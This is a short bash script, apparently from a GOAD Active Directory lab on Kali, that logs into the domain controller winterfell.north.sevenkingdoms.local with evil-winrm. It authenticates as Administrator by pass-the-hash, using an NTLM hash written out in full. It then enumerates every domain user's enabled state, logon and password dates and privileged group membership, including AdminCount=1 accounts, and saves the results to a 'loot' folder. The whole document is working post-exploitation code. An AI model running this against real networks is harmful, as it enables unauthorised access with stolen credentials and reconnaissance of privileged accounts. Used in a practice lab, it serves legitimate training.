#!/usr/bin/env bash
# Dump every user in north.sevenkingdoms.local with high-value attributes.
# Saves to _loot/north_users.txt.

LOOT=/home/kali/Desktop/GOAD-DOC/4.7_committee-demos/_loot
mkdir -p "$LOOT"

evil-winrm -i winterfell.north.sevenkingdoms.local \
  -u Administrator -H dbd13e1c4e338284ac4e9874f7de6ef4 <<'PS_EOF'
Import-Module ActiveDirectory
Write-Host "[*] Total user count in north.sevenkingdoms.local:"
(Get-ADUser -Filter *).Count
Write-Host ""
Write-Host "[*] All users with sensitive attributes:"
Get-ADUser -Filter * -Properties SamAccountName, AdminCount, LastLogonDate, PasswordLastSet, MemberOf, Enabled |
  Select SamAccountName,
         @{N='Enabled';E={$_.Enabled}},
         @{N='AdminCount';E={$_.AdminCount}},
         @{N='LastLogon';E={if($_.LastLogonDate){$_.LastLogonDate.ToString('yyyy-MM-dd')}else{'never'}}},
         @{N='PwdLastSet';E={if($_.PasswordLastSet){$_.PasswordLastSet.ToString('yyyy-MM-dd')}else{'never'}}},
         @{N='Privileged';E={($_.MemberOf -join '|') -match 'Admin'}} |
  Format-Table -AutoSize
Write-Host ""
Write-Host "[*] Accounts with AdminCount=1 (canonical privileged accounts):"
Get-ADUser -Filter {AdminCount -eq 1} -Properties AdminCount, MemberOf |
  Select SamAccountName, @{N='Member of admin-equivalent groups';E={($_.MemberOf | %{($_ -split ',')[0] -replace 'CN='}) -join ', '}} |
  Format-Table -AutoSize
exit
PS_EOF
